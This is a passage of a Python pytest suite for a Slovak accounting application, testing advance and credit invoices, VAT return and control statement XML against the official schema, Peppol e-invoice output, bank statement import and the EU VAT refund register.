    assert "<cbc:InvoiceTypeCode>386</cbc:InvoiceTypeCode>" in x and ">0.00</cbc:PayableAmount>" in x
    assert C.get(U + f"/documents/{dp['id']}/qr.svg").status_code == 404 and C.get(U + f"/documents/{dp['id']}/invoice.pdf").content[:5] == b"%PDF-"
    # vyúčtovacia faktúra: celá na 311, potom 343/324 (storno dane z preddavku) a 324/311
    fv = C.post(U + "/invoices", json={"kind": "FV", "partner_id": z["partner_id"], "advance_of": z["id"], "date_issue": "2026-12-15", "date_tax": "2026-12-15",
                                       "lines": [{"text": "Projekt - vyúčtovanie", "qty": 1, "unit": "projekt", "price": 1500, "vat_code": "V23"}], "post": True}).json()
    assert fv["total"] == 1845 and fv["to_pay"] == 615 and not fv["ai_note"]
    e = {(r["md"], r["d"]): r for r in fv["entries"]}
    assert round(sum(r["amount"] for r in fv["entries"] if r["md"] == "311"), 2) == 1845
    assert e[("343", "324")]["amount"] == 230 and e[("324", "311")]["amount"] == 1230 and e[("324", "311")]["ref_d"] == fv["vs"]
    d1 = rows("2026-12")
    assert round(d1["r03"] - d0["r03"], 2) == 500 and round(d1["r04"] - d0["r04"], 2) == 115       # v decembri len rozdiel
    items = [o for o in C.get(U + "/reports/open-items").json() if o["partner_id"] == z["partner_id"]]
    assert not [o for o in items if o["account"].startswith("324") and o["ref"] == z["vs"]]         # preddavok je vyrovnaný
    assert [o["balance"] for o in items if o["ref"] == fv["vs"]] == [615.0]                           # pohľadávka = doplatok
    x = C.get(U + f"/documents/{fv['id']}/peppol.xml").text
    assert ">1230.00</cbc:PrepaidAmount>" in x and ">615.00</cbc:PayableAmount>" in x
    assert C.get(U + f"/documents/{fv['id']}/invoice.pdf").content[:5] == b"%PDF-" and C.get(U + f"/documents/{fv['id']}/qr.svg").status_code == 200
    assert C.post(U + "/invoices", json={"kind": "FV", "partner_id": z["partner_id"], "advance_of": z["id"],
                                         "lines": [{"text": "x", "price": 10, "vat_code": "V23"}]}).status_code == 400      # už vyúčtovaná
    zz = C.get(U + f"/documents/{z['id']}").json()
    assert zz["paid"] == 1230 and [l["type"] for l in zz["linked"]] == ["advance", "final"]
    assert "projekt" in C.get(U + "/lookups").json()["units"]


def test_credit_notes_issued_and_received():
    rows = lambda per: C.get(U + f"/vat/{per}").json()["dph"]["rows"]
    kv = lambda per: C.get(U + f"/vat/{per}").json()["kv"]["sections"]
    fv = C.post(U + "/invoices", json={"kind": "FV", "partner": "Vzorový odberateľ, a. s.", "date_issue": "2026-10-05", "date_tax": "2026-10-05",
                                       "lines": [{"text": "Dodávka", "qty": 10, "price": 100, "vat_code": "V23"}], "post": True}).json()
    d0 = rows("2026-12")
    cn = C.post(U + "/invoices", json={"kind": "FV", "partner_id": fv["partner_id"], "corrects": fv["id"], "date_issue": "2026-12-03",
                                       "lines": [{"text": "Vrátenie 2 ks", "qty": -2, "price": 100, "vat_code": "V23"}], "post": True}).json()
    assert cn["total"] == -246 and cn["to_pay"] == -246 and cn["date_tax"] == "2026-12-03" and cn["meta"]["invoice"]["type"] == "credit"
    assert {(e["md"], e["d"], e["amount"]) for e in cn["entries"]} == {("602", "311", 200.0), ("343", "311", 46.0)}
    d1 = rows("2026-12")                                                               # rozdiel ide do obdobia vyhotovenia (§ 25 ods. 3), do r. 24 a 25
    assert round(d1["r24"] - d0["r24"], 2) == -200 and round(d1["r25"] - d0["r25"], 2) == -46 and (d1["r03"], d1["r04"], d1["r17"]) == (d0["r03"], d0["r04"], d0["r17"])
    res = lambda r: r["r32"] - r["r33"]
    assert round(res(d1) - res(d0), 2) == -46                                          # r. 32 = r. 17 - odpočet ± r. 25 ± r. 28
    c1 = [i for i in kv("2026-12")["C1"] if i["f"] == cn["ext_number"]]
    assert len(c1) == 1 and c1[0]["fp"] == fv["ext_number"] and c1[0]["z"] == -200 and c1[0]["d"] == -46
    assert f'FO="{cn["ext_number"]}" FP="{fv["ext_number"]}" ZR="-200" DR="-46"' in C.get(U + "/vat/2026-12/kv.xml").text
    items = [o for o in C.get(U + "/reports/open-items").json() if o["ref"] == fv["vs"] and o["account"].startswith("311")]
    assert [o["balance"] for o in items] == [984.0]                                    # 1230 - 246 na pôvodnej faktúre
    x = C.get(U + f"/documents/{cn['id']}/peppol.xml").text
    assert "<cbc:InvoiceTypeCode>384</cbc:InvoiceTypeCode>" in x and f"<cbc:ID>{fv['ext_number']}</cbc:ID>" in x and ">-246.00</cbc:PayableAmount>" in x
    assert '<cbc:InvoicedQuantity unitCode="C62">-2</cbc:InvoicedQuantity>' in x and ">100.00</cbc:PriceAmount>" in x
    assert C.get(U + f"/documents/{cn['id']}/invoice.pdf").content[:5] == b"%PDF-" and C.get(U + f"/documents/{cn['id']}/qr.svg").status_code == 404
    # prijatý dobropis: záporný základ otočí strany, odpočet sa zníži, KV oddiel C2
    fp = C.post(U + "/documents", json={"kind": "FP", "partner": {"name": "Dodávateľ papiera, s. r. o.", "ic_dph": "SK2099000077"}, "ext_number": "FA-501",
                                        "date_issue": "2026-10-08", "post": True, "lines": [{"account": "501", "base": 400, "vat_code": "N23"}]}).json()
    b0 = rows("2026-12")
    dob = C.post(U + "/documents", json={"kind": "FP", "partner_id": fp["partner_id"], "ext_number": "DOB-17", "corrects": "FA-501",
                                         "date_issue": "2026-12-04", "post": True, "lines": [{"account": "501", "base": -100, "vat_code": "N23"}]}).json()
    assert {(e["md"], e["d"], e["amount"]) for e in dob["entries"]} == {("321", "501", 100.0), ("321", "343", 23.0)}
    b1 = rows("2026-12")                                                               # oprava odpočítanej dane: r. 28 so znamienkom plus, r. 19 a 21 sa nemenia
    assert round(b1["r28"] - b0["r28"], 2) == 23 and (b1["r19"], b1["r21"]) == (b0["r19"], b0["r21"]) and round(res(b1) - res(b0), 2) == 23
    rec = C.get(U + "/vat/2026-12/records").json()
    assert rec["agrees"] and {r["rows"] for s in rec["sections"] for r in s["rows"] if r["note"]} == {"24, 25", "28"}
    c2 = [i for i in kv("2026-12")["C2"] if i["f"] == "DOB-17"]
    assert len(c2) == 1 and c2[0]["fp"] == "FA-501" and c2[0]["z"] == -100 and c2[0]["d"] == -23


def test_received_advance_invoice_chain():
    rows = lambda per: C.get(U + f"/vat/{per}").json()["dph"]["rows"]
    zp = C.post(U + "/documents", json={"kind": "ZP", "partner": {"name": "Stavebniny Test, s. r. o.", "ic_dph": "SK2099000088", "iban": "SK2309000000005000000777"},
                                        "ext_number": "ZAL-2026-44", "vs": "202644", "date_issue": "2026-11-02", "date_due": "2026-11-09",
                                        "lines": [{"account": "501", "base": 2000, "vat_code": "N23"}]}).json()
    assert zp["kind"] == "ZP" and zp["status"] == "posted" and not zp["entries"] and zp["total"] == 2460 and zp["paid"] == 0
    oi = [o for o in C.get(U + "/reports/open-items").json() if o.get("advance") and o["ref"] == "202644"]
    assert len(oi) == 1 and oi[0]["balance"] == -2460 and oi[0]["side"] == "P"            # v záväzkoch na úhradu
    x = C.post(U + "/export/sepa.xml", json={"date": "2026-11-09", "items": [{"account": "ZP", "partner_id": zp["partner_id"], "ref": "202644"}]}).text
    assert "<InstdAmt Ccy=\"EUR\">2460.00</InstdAmt>" in x and "/VS0000202644" in x
    from app import db
    iban = db.one("SELECT iban FROM companies WHERE id=?", (CID,))["iban"]
    camt = f"""<?xml version="1.0"?><Document xmlns="urn:iso:std:iso:20022:tech:xsd:camt.053.001.02"><BkToCstmrStmt><Stmt><Id>ZP-1</Id>
      <Acct><Id><IBAN>{iban}</IBAN></Id></Acct><Ntry><Amt Ccy="EUR">2460.00</Amt><CdtDbtInd>DBIT</CdtDbtInd><BookgDt><Dt>2026-11-09</Dt></BookgDt>
      <NtryDtls><TxDtls><Refs><EndToEndId>/VS202644</EndToEndId></Refs><RltdPties><Cdtr><Nm>Stavebniny Test, s. r. o.</Nm></Cdtr></RltdPties>
      <RmtInf><Ustrd>zaloha</Ustrd></RmtInf></TxDtls></NtryDtls></Ntry></Stmt></BkToCstmrStmt></Document>"""
    bv = C.get(U + f"/documents/{C.post(U + '/inbox?filename=vypis_zp.xml', content=camt.encode()).json()['doc_id']}").json()
    assert [(e["md"], e["d"], e["amount"], e["ref"]) for e in bv["entries"]] == [("314", "221", 2460.0, "202644")]
    C.post(U + f"/documents/{bv['id']}/post")
    zp = C.get(U + f"/documents/{zp['id']}").json()
    assert zp["paid"] == 2460 and not [o for o in C.get(U + "/reports/open-items").json() if o.get("advance") and o["ref"] == "202644"]
    n0 = rows("2026-11")
    dp = C.post(U + f"/documents/{zp['id']}/received-payment-invoice", json={"ext_number": "DD-2026-9"}).json()
    assert dp["kind"] == "FP" and dp["date_tax"] == "2026-11-09" and [(e["md"], e["d"], e["amount"], e["vat_base"]) for e in dp["entries"]] == [("343", "314", 460.0, 2000.0)]
    n1 = rows("2026-11")
    assert round(n1["r19"] - n0["r19"], 2) == 460                                          # odpočet zo zaplateného preddavku v novembri
    d0 = rows("2026-12")
    fp = C.post(U + "/documents", json={"kind": "FP", "partner_id": zp["partner_id"], "ext_number": "FA-2026-300", "date_issue": "2026-12-10", "post": True,
                                        "lines": [{"account": "501", "base": 3000, "vat_code": "N23"}]}).json()
    assert [a["id"] for a in fp["advances"]] == [zp["id"]]
    fp = C.post(U + f"/documents/{fp['id']}/settle-advance", json={"zp_id": zp["id"]}).json()
    e = {(r["md"], r["d"]): r["amount"] for r in fp["entries"]}
    assert e[("314", "343")] == 460 and e[("321", "314")] == 2460 and e[("501", "321")] == 3000 and e[("343", "321")] == 690
    d1 = rows("2026-12")
    assert round(d1["r19"] - d0["r19"], 2) == 230                                          # v decembri len rozdiel 690 - 460
    items = [o for o in C.get(U + "/reports/open-items").json() if o["partner_id"] == zp["partner_id"] and o["ref"] in (fp["vs"], "202644")]
    assert [(o["account"], o["balance"]) for o in items] == [("321", -1230.0)]             # 314 je vyrovnaná, ostáva doplatok
    assert C.post(U + f"/documents/{fp['id']}/settle-advance", json={"zp_id": zp["id"]}).status_code == 400


def _kv_errors(xml) -> list[str]:
    """Chyby kontrolného výkazu podľa zverejnenej schémy Finančnej správy, na ktorú súbor sám ukazuje (tests/xsd, bez úprav)."""
    import pytest
    etree = pytest.importorskip("lxml.etree")
    doc = etree.fromstring(xml if isinstance(xml, bytes) else xml.encode("utf-8"))
    schema = etree.XMLSchema(etree.parse(str(pathlib.Path(__file__).parent / "xsd" / doc.nsmap[None].rsplit("/", 1)[1])))
    return [] if schema.validate(doc) else [str(e) for e in schema.error_log][:5]


def test_kv_xml_validates_against_official_xsd():
    """XSD z ekr.financnasprava.sk (kv_dph_2025.xsd), presne ako je zverejnený."""
    import pytest
    etree = pytest.importorskip("lxml.etree")
    V = f"/api/v1/c/{C.post('/api/v1/demo').json()['id']}"       # čistá firma: v spoločnej sú aj doklady bez IČ DPH dodávateľa
    fv = C.post(V + "/invoices", json={"kind": "FV", "partner": "Vzorový odberateľ, a. s.", "date_issue": "2026-11-05", "post": True,
                                       "lines": [{"text": "Dodávka", "qty": 10, "price": 100, "vat_code": "V23"}]}).json()
    C.post(V + "/invoices", json={"kind": "FV", "partner_id": fv["partner_id"], "corrects": fv["id"], "date_issue": "2026-12-03", "post": True,
                                  "lines": [{"text": "Vrátenie", "qty": -2, "price": 100, "vat_code": "V23"}]})
    sup = {"name": "Dodávateľ papiera, s. r. o.", "ic_dph": "SK2099000077"}
    C.post(V + "/documents", json={"kind": "FP", "partner": sup, "ext_number": "FA-501", "date_issue": "2026-12-01", "post": True,
                                   "lines": [{"account": "501", "base": 400, "vat_code": "N23"}]})
    C.post(V + "/documents", json={"kind": "FP", "partner": sup, "ext_number": "DOB-17", "corrects": "FA-501", "date_issue": "2026-12-04", "post": True,
                                   "lines": [{"account": "501", "base": -100, "vat_code": "N23"}]})
    seen = set()
    for per in ("2026-11", "2026-12"):
        x = C.get(V + f"/vat/{per}/kv.xml").content
        assert not _kv_errors(x), (_kv_errors(x), C.get(V + f"/vat/{per}").json()["kv"]["warnings"])
        doc = etree.fromstring(x)
        seen |= {el.tag.split("}")[1] for el in doc.iter() if "}" in el.tag}
    assert {"A1", "B1", "B2", "B31", "C1", "C2", "D2"} <= seen       # oddiely vrátane opravných faktúr boli naozaj vo výkaze


def test_control_statement_schema_follows_the_period_for_all_rates_and_kinds():
    """Za obdobia od januára 2025 KVDPH_2025 s vlastným menným priestorom, za staršie KVDPH_2021. Riadny, opravný aj dodatočný výkaz so sadzbami 23, 19 a 5
    prejdú zverejnenou schémou bez úprav; mesačný aj štvrťročný."""
    import re
    from app import vat
    NS = "https://ekr.financnasprava.sk/Formulare/XSD/kv_dph_%s.xsd"
    head = lambda x: re.search(r'<(KVDPH_\d+) xmlns="([^"]+)">', x).groups()
    kinds = lambda x: re.search(r"<Druh>(.)</Druh>", x).group(1)
    rates = lambda x, tag: {int(s) for s in re.findall(rf'<{tag} [^>]*\bS="(\d+)"', x)}
    cid = C.post("/api/v1/companies", json={"name": "Schéma KV s. r. o.", "ico": "99000661", "dic": "2099000661", "ic_dph": "SK2099000661", "vat_payer": 1, "year": 2026}).json()["id"]
    V = f"/api/v1/c/{cid}"
    odb, dod = {"name": "Odberateľ KV 25", "ic_dph": "SK2099000662"}, {"name": "Dodávateľ KV 25", "ic_dph": "SK2099000663"}

    def doc(kind, num, day, partner, rows, **kw):
        d = C.post(V + "/documents", json={"kind": kind, "ext_number": num, "vs": re.sub(r"\D", "", num), "date_issue": day, "date_tax": day, "partner": partner, "post": True,
                                           "lines": [{"account": a, "base": b, "vat_code": c} for a, b, c in rows], **kw})
        assert d.status_code == 200, d.text
        return d.json()["id"]
    sale, buy = [("602", 1000, "V23"), ("604", 200, "V19"), ("604", 100, "V5")], [("518", 300, "N23"), ("501", 80, "N19"), ("501", 40, "N5")]
    doc("FV", "FV1", "2026-12-05", odb, sale)
    first = doc("FP", "FP1", "2026-12-06", dod, buy)
    doc("FP", "DOB1", "2026-12-10", dod, [(a, -b / 10, c) for a, b, c in buy], corrects="FP1")
    r, o = C.get(V + "/vat/2026-12/kv.xml").text, C.get(V + "/vat/2026-12/kv.xml?kind=O").text
    for x, kind in ((r, "R"), (o, "O")):
        assert head(x) == ("KVDPH_2025", NS % 2025) and kinds(x) == kind and x.rstrip().endswith("</KVDPH_2025>") and "KOpr" not in x
        assert rates(x, "A1") == rates(x, "B2") == rates(x, "C2") == {23, 19, 5} and not _kv_errors(x), _kv_errors(x)
    # dodatočný: po uzavretí sa prijatá faktúra zmení vo všetkých sadzbách a pribudne vystavená
    assert C.post(V + "/vat/2026-12/close").status_code == 200 and C.post(V + "/vat/2026-12/reopen").status_code == 200
    assert C.post(V + f"/documents/{first}/unpost").status_code == 200 and C.delete(V + f"/documents/{first}").status_code == 200
    doc("FP", "FP1", "2026-12-06", dod, [(a, b + 10, c) for a, b, c in buy])
    doc("FV", "FV2", "2026-12-20", odb, sale)
    d = C.get(V + "/vat/2026-12/kv.xml?kind=D").text
    assert head(d) == ("KVDPH_2025", NS % 2025) and kinds(d) == "D" and rates(d, "A1") == rates(d, "B2") == {23, 19, 5}
    assert sorted(re.findall(r'<B2 [^>]*KOpr="(\d)"', d)) == ["1"] * 3 + ["2"] * 3 and re.findall(r'<A1 [^>]*KOpr="(\d)"', d) == ["2"] * 3
    assert not _kv_errors(d), _kv_errors(d)
    # hranica: rozhoduje zdaňovacie obdobie, nie deň podania
    co = {"name": "Hranica s. r. o.", "ic_dph": "SK2099000661", "city": "Nitra", "zip": "94901", "street": "Dlhá", "street_no": "1"}

    def made(period, rate, kind="R"):
        a1 = ["A1", {"Odb": "SK2099000662", "F": "F1", "Den": f"{period[:4]}-{'12' if period[5:] in ('12', 'Q4') else '01'}-15", "Z": "100", "D": str(rate), "S": str(rate)}]
        return vat.kv_xml(co, {"period": period}, kind, [[*a1, 2 if kind == "D" else None]])
    for period, rate, form in (("2024-12", 20, 2021), ("2024-Q4", 10, 2021), ("2025-01", 23, 2025), ("2025-Q1", 19, 2025), ("2027-01", 5, 2025), ("2027-Q1", 23, 2025)):
        for kind in "ROD":
            x = made(period, rate, kind)
            assert head(x) == (f"KVDPH_{form}", NS % form) and x.rstrip().endswith(f"</KVDPH_{form}>") and not _kv_errors(x), (period, kind, _kv_errors(x))
    # skúška naozaj kontroluje: starý koreň so sadzbou 23 a nový koreň s rokom 2024 schémou neprejdú
    assert _kv_errors(made("2024-12", 23)) and _kv_errors(made("2025-01", 23).replace("<Rok>2025</Rok>", "<Rok>2024</Rok>"))


def test_imported_peppol_credit_notes():
    """Dobropis dodávateľa cez schránku: UBL CreditNote (381, kladné sumy) aj záporná faktúra typu 384."""
    import re
    V = f"/api/v1/c/{C.post('/api/v1/demo').json()['id']}"
    src = (pathlib.Path(__file__).parent.parent / "sample" / "peppol_faktura_prijata.xml").read_text(encoding="utf-8")
    head = src[:src.index("  <cac:TaxTotal>")]
    ref = ("  <cac:BillingReference><cac:InvoiceDocumentReference><cbc:ID>2026120045</cbc:ID></cac:InvoiceDocumentReference></cac:BillingReference>\n"
           "  <cac:AccountingSupplierParty>")

    def body(sign, base, vat, line, qty_tag):
        b, v = sign * base, sign * vat
        cat = "<cbc:ID>S</cbc:ID><cbc:Percent>23</cbc:Percent><cac:TaxScheme><cbc:ID>VAT</cbc:ID></cac:TaxScheme>"
        return f"""  <cac:TaxTotal><cbc:TaxAmount currencyID="EUR">{v:.2f}</cbc:TaxAmount><cac:TaxSubtotal><cbc:TaxableAmount currencyID="EUR">{b:.2f}</cbc:TaxableAmount>
    <cbc:TaxAmount currencyID="EUR">{v:.2f}</cbc:TaxAmount><cac:TaxCategory>{cat}</cac:TaxCategory></cac:TaxSubtotal></cac:TaxTotal>
  <cac:LegalMonetaryTotal><cbc:LineExtensionAmount currencyID="EUR">{b:.2f}</cbc:LineExtensionAmount><cbc:TaxExclusiveAmount currencyID="EUR">{b:.2f}</cbc:TaxExclusiveAmount>
    <cbc:TaxInclusiveAmount currencyID="EUR">{b + v:.2f}</cbc:TaxInclusiveAmount><cbc:PayableAmount currencyID="EUR">{b + v:.2f}</cbc:PayableAmount></cac:LegalMonetaryTotal>
  <cac:{line}><cbc:ID>1</cbc:ID><cbc:{qty_tag} unitCode="MON">{sign}</cbc:{qty_tag}><cbc:LineExtensionAmount currencyID="EUR">{b:.2f}</cbc:LineExtensionAmount>
    <cac:Item><cbc:Name>Zľava z nájmu</cbc:Name><cac:ClassifiedTaxCategory>{cat}</cac:ClassifiedTaxCategory></cac:Item>
    <cac:Price><cbc:PriceAmount currencyID="EUR">{base:.2f}</cbc:PriceAmount></cac:Price></cac:{line}>\n"""

    def variant(number, date, credit):
        h = head.replace("<cbc:ID>2026120045</cbc:ID>", f"<cbc:ID>{number}</cbc:ID>", 1).replace("<cbc:PaymentID>2026120045", f"<cbc:PaymentID>{number}")
        h = re.sub(r"\s*<cbc:TaxPointDate>.*?</cbc:TaxPointDate>", "", h).replace("<cbc:IssueDate>2026-12-02", f"<cbc:IssueDate>{date}", 1)
        h = h.replace("  <cac:AccountingSupplierParty>", ref, 1)
        if credit:
            h = re.sub(r"\s*<cbc:DueDate>.*?</cbc:DueDate>", "", h.replace("Invoice-2", "CreditNote-2").replace("<Invoice ", "<CreditNote "))
            return h.replace("<cbc:InvoiceTypeCode>380</cbc:InvoiceTypeCode>", "<cbc:CreditNoteTypeCode>381</cbc:CreditNoteTypeCode>") + body(1, 200, 46, "CreditNoteLine", "CreditedQuantity") + "</CreditNote>"
        return h.replace("<cbc:InvoiceTypeCode>380<", "<cbc:InvoiceTypeCode>384<") + body(-1, 100, 23, "InvoiceLine", "InvoicedQuantity") + "</Invoice>"

    orig = C.post(V + "/inbox?filename=fa.xml", content=src.encode()).json()
    C.post(V + f"/documents/{orig['id']}/post")
    r0 = C.get(V + "/vat/2026-12").json()["dph"]["rows"]
    for number, date, credit, total in (("2026129001", "2026-12-08", True, -246.0), ("2026129002", "2026-12-09", False, -123.0)):
        d = C.post(V + f"/inbox?filename={number}.xml", content=variant(number, date, credit).encode()).json()
        assert d["kind"] == "FP" and d["status"] == "proposed" and d["total"] == total and d["meta"]["corrects"] == {"number": "2026120045"}
        assert {(e["md"], e["d"], e["vat_part"]) for e in d["entries"]} == {("321", "518", "Z"), ("321", "343", "D")}        # opačné strany
        assert {e["ref"] for e in d["entries"]} == {orig["vs"]} and all(e["status"] == "draft" for e in d["entries"])     # páruje sa s pôvodnou
        assert C.post(V + f"/documents/{d['id']}/post").status_code == 200
    vat = C.get(V + "/vat/2026-12").json()
    assert round(vat["dph"]["rows"]["r28"] - r0["r28"], 2) == 69 and vat["dph"]["rows"]["r19"] == r0["r19"]      # oprava odpočítanej dane ide do r. 28
    c2 = {i["f"]: i for i in vat["kv"]["sections"]["C2"]}
    assert (c2["2026129001"]["fp"], c2["2026129001"]["z"], c2["2026129001"]["d"]) == ("2026120045", -200.0, -46.0)
    assert (c2["2026129002"]["fp"], c2["2026129002"]["z"], c2["2026129002"]["d"]) == ("2026120045", -100.0, -23.0)
    item = [o for o in C.get(V + "/reports/open-items").json() if o["ref"] == orig["vs"] and o["account"].startswith("321")]
    assert [o["balance"] for o in item] == [round(-(1574.40 - 246 - 123), 2)]                                           # záväzok znížený o dobropisy


def test_peppol_output_rules_found_by_validator():
    """Poistky na chyby, ktoré našla validácia pravidlami OpenPeppol 2026.11 (tools/validate_peppol.py)."""
    import re
    V = f"/api/v1/c/{C.post('/api/v1/demo').json()['id']}"
    px = lambda d: C.get(V + f"/documents/{d['id']}/peppol.xml")
    inv = lambda **k: C.post(V + "/invoices", json={"kind": "FV", "post": True, **k}).json()
    de = {"name": "Kunde GmbH", "ic_dph": "DE999000009", "country": "DE", "city": "Berlin"}
    x = px(inv(partner=de, lines=[{"text": "Consulting", "qty": 4, "unit": "hod", "price": 90, "vat_code": "VEUS"}])).text
    assert not re.search(r"<cbc:\w+(\s[^>]*)?>\s*</cbc:\w+>|<cbc:\w+\s*/>", x)                      # R008: žiadne prázdne elementy
    assert "<cbc:ID>AE</cbc:ID>" in x and "VATEX-EU-AE" in x and "<cbc:ID>K</cbc:ID>" not in x       # služba do IČŠ = prenos, nie K
    assert '<cbc:EndpointID schemeID="9930">DE999000009</cbc:EndpointID>' in x                       # adresa zahraničného partnera z IČ DPH
    x = px(inv(partner=de, lines=[{"text": "Tovar", "qty": 4, "price": 90, "vat_code": "VEUT"}])).text
    assert "<cbc:ID>K</cbc:ID>" in x and "<cbc:ActualDeliveryDate>" in x and re.search(r"<cac:DeliveryLocation>.*<cbc:IdentificationCode>DE<", x, re.S)
    x = px(inv(partner="Vzorový odberateľ, a. s.", lines=[{"text": "Poistenie", "price": 300, "vat_code": "VOSL"}])).text
    assert "<cbc:ID>E</cbc:ID>" in x and "<cbc:TaxExemptionReason>dodanie je oslobodené od dane</cbc:TaxExemptionReason>" in x and "VATEX-EU-O" not in x
    r = px(inv(partner={"name": "Bez identifikácie"}, lines=[{"text": "x", "price": 10, "vat_code": "V23"}]))
    assert r.status_code == 400 and "elektronickú adresu" in r.json()["detail"]
    nid = C.post("/api/v1/companies", json={"name": "Neplatiteľ s. r. o.", "ico": "12345678", "dic": "2012345678", "vat_payer": 0, "year": 2026}).json()["id"]
    d = C.post(f"/api/v1/c/{nid}/invoices", json={"kind": "FV", "post": True, "partner": {"name": "Odberateľ", "dic": "2099000011"}, "lines": [{"text": "Služba", "price": 120}]}).json()
    x = C.get(f"/api/v1/c/{nid}/documents/{d['id']}/peppol.xml").text
    assert "<cbc:ID>O</cbc:ID>" in x and "<cbc:Percent>" not in x and "VATEX-EU-O" in x               # BR-O-05: bez sadzby


def test_vat_payment_order_pdf_mail_and_quarterly_symbol():
    V = f"/api/v1/c/{C.post('/api/v1/demo').json()['id']}"
    assert C.patch(V, json={"oud": "8000000008"}).status_code == 400                      # preklep neprejde kontrolou modulo 11
    C.patch(V, json={"oud": "500240-8000000007/8180", "email": "klient@example.sk"})      # prijme aj celé číslo účtu
    from app import taxacct
    assert taxacct.iban("500240", "8000000007") == "SK8381805002408000000007"             # kontrolné číslice spočítané nezávisle od programu (ISO 13616)
    acc = {a["tax"]: a for a in C.get(V + "/lookups").json()["tax_accounts"]}
    assert acc["dph"]["iban"] == taxacct.iban("500240", "8000000007") and acc["dppo"]["account"] == "500224-8000000007/8180"
    assert len({a["iban"] for a in acc.values()}) == 19                                   # jeden OÚD, iný účet pre každú daň
    assert (acc["odvod_regul"]["prefix"], acc["dft"]["prefix"], acc["dorovnavacia"]["prefix"], acc["sladene"]["prefix"]) == ("501382", "501403", "501411", "501390")
    assert all(sum(int(d) * w for d, w in zip(a["prefix"], (10, 5, 8, 4, 2, 1))) % 11 == 0 for a in acc.values())   # predčíslia sedia na modulo 11
    v = C.get(V + "/vat/2026-11").json()
    pay = v["dph"]["payment"]
    assert pay["vs"] == "1100112026" and v["label"] == "november 2026"
    assert v["mail"]["subject"].endswith("- DPH za mesiac 11/2026") and v["mail"]["to"] == "klient@example.sk"
    assert "údaje pre úhradu DPH za november 2026" in v["mail"]["body"] and pay["vs"] in v["mail"]["body"]
    pdf = C.get(V + "/vat/2026-11/payment.pdf")
    assert pdf.status_code == 200 and pdf.content[:5] == b"%PDF-"
    x = C.get(V + "/vat/2026-11/payment.xml").text
    assert acc["dph"]["iban"] in x and "/VS1100112026" in x and pay["iban"] == acc["dph"]["iban"]
    q = C.get(V + "/vat/2026-Q4").json()                                   # štvrťročný platiteľ: 11004QRRRR podľa zoznamu FR SR
    assert q["dph"]["payment"]["vs"] == "1100442026" and q["label"] == "IV. štvrťrok 2026" and q["mail"]["subject"].endswith("DPH za štvrťrok Q4/2026")
    assert C.get(V + "/vat/2026-Q4/payment.pdf").content[:5] == b"%PDF-"


def test_eu_vat_refund_register():
    """Zahraničná DPH do nákladov, nárok 378/648, vrátenie v nižšej sume 548/378 (usmernenie MF/014716/2006-721)."""
    V = f"/api/v1/c/{C.post('/api/v1/demo').json()['id']}"
    r0 = C.get(V + "/vat/2026-10").json()["dph"]["rows"]
    hotel = {"name": "Hotel Berlin GmbH", "ic_dph": "DE123456789", "country": "DE"}
    fa = C.post(V + "/documents", json={"kind": "FP", "partner": hotel, "ext_number": "H-771", "date_issue": "2026-10-12", "post": True,
                                        "lines": [{"account": "518.900", "base": 400, "vat_code": "REF", "vat": 28, "text": "Ubytovanie"}]}).json()
    assert {(e["md"], e["d"], e["amount"], e["vat_code"], e["vat_country"], e["vat_base"]) for e in fa["entries"]} == {
        ("518.900", "321", 400.0, None, None, None), ("518.900", "321", 28.0, "REF", "DE", 400.0)}          # DPH ide do nákladov
    C.post(V + "/documents", json={"kind": "FP", "partner": hotel, "ext_number": "H-802", "date_issue": "2026-10-20", "post": True,
                                   "lines": [{"account": "518.900", "base": 100, "vat_code": "REF", "vat": 7}]})
    fuel = C.post(V + "/documents", json={"kind": "FP", "partner": {"name": "Tankstelle AT", "ic_dph": "ATU12345678", "country": "AT"}, "ext_number": "T-1",
                                          "date_issue": "2026-10-21", "post": True, "lines": [{"account": "501.900", "base": 50, "vat_code": "REF", "vat": 10}]}).json()
    assert C.post(V + "/documents", json={"kind": "FP", "partner": hotel, "ext_number": "X", "date_issue": "2026-10-22",
                                          "lines": [{"account": "518", "base": 10, "vat_code": "REF"}]}).status_code == 400             # bez sumy DPH
    assert C.get(V + "/vat/2026-10").json()["dph"]["rows"] == r0                                             # mimo priznania
    reg = C.get(V + "/vat-refund?year=2026").json()
    cc = {c["country"]: c for c in reg["countries"]}
    assert reg["deadline"] == "2027-09-30" and cc["DE"]["open"] == 35 and cc["AT"]["open"] == 10 and len(cc["DE"]["rows"]) == 2
    at_row = cc["AT"]["rows"][0]["entry_id"]
    reg = C.post(V + "/vat-refund/skip", json={"entry_ids": [at_row], "year": 2026}).json()                # pod limitom: ostáva v nákladoch
    assert {c["country"]: (c["open"], c["skipped"]) for c in reg["countries"]}["AT"] == (0, 10)
    assert C.post(V + "/vat-refund/claims", json={"country": "AT", "year": 2026}).status_code == 400
    cl = C.post(V + "/vat-refund/claims", json={"country": "DE", "year": 2026, "date": "2026-12-31"}).json()
    assert cl["code"] == "VR-DE-2026" and cl["claimed"] == 35 and cl["status"] == "prepared"
    doc = C.get(V + f"/documents/{cl['doc_id']}").json()
    assert [(e["md"], e["d"], e["amount"], e["ref"]) for e in doc["entries"]] == [("378.900", "648", 35.0, "VR-DE-2026")]
    assert {c["country"]: c for c in C.get(V + "/vat-refund?year=2026").json()["countries"]}["DE"]["open"] == 0
    assert C.post(V + f"/vat-refund/claims/{cl['id']}/status", json={"status": "filed", "date": "2027-03-01"}).json()["status"] == "filed"
    C.post(V + "/entries", json={"date": "2027-06-10", "md": "221", "d": "378.900", "amount": 30, "text": "Vrátenie DPH DE", "ref": "VR-DE-2026"})
    done = C.post(V + f"/vat-refund/claims/{cl['id']}/status", json={"status": "refunded", "amount": 30, "date": "2027-06-10"}).json()
    assert done["status"] == "refunded" and done["refunded"] == 30
    j = C.get(V + "/journal?account=378.900&date_from=2026-01-01&date_to=2027-12-31").json()
    assert {(e["md"], e["d"], e["amount"]) for e in j} == {("378.900", "648", 35.0), ("221", "378.900", 30.0), ("548", "378.900", 5.0)}
    assert not [o for o in C.get(V + "/reports/open-items").json() if o["ref"] == "VR-DE-2026"]            # pohľadávka je vyrovnaná
    assert C.post(V + f"/vat-refund/claims/{cl['id']}/status", json={"status": "rejected"}).status_code == 400


def test_statements_pod_presentation_and_tax_loss_register():
    cid = C.post("/api/v1/companies", json={"name": "Výkazy test s. r. o.", "vat_payer": 0, "year": 2031}).json()["id"]
    V = f"/api/v1/c/{cid}"
    ent = lambda date, md, d, amount, **k: C.post(V + "/entries", json={"date": date, "md": md, "d": d, "amount": amount, "text": "t", **k}).json()
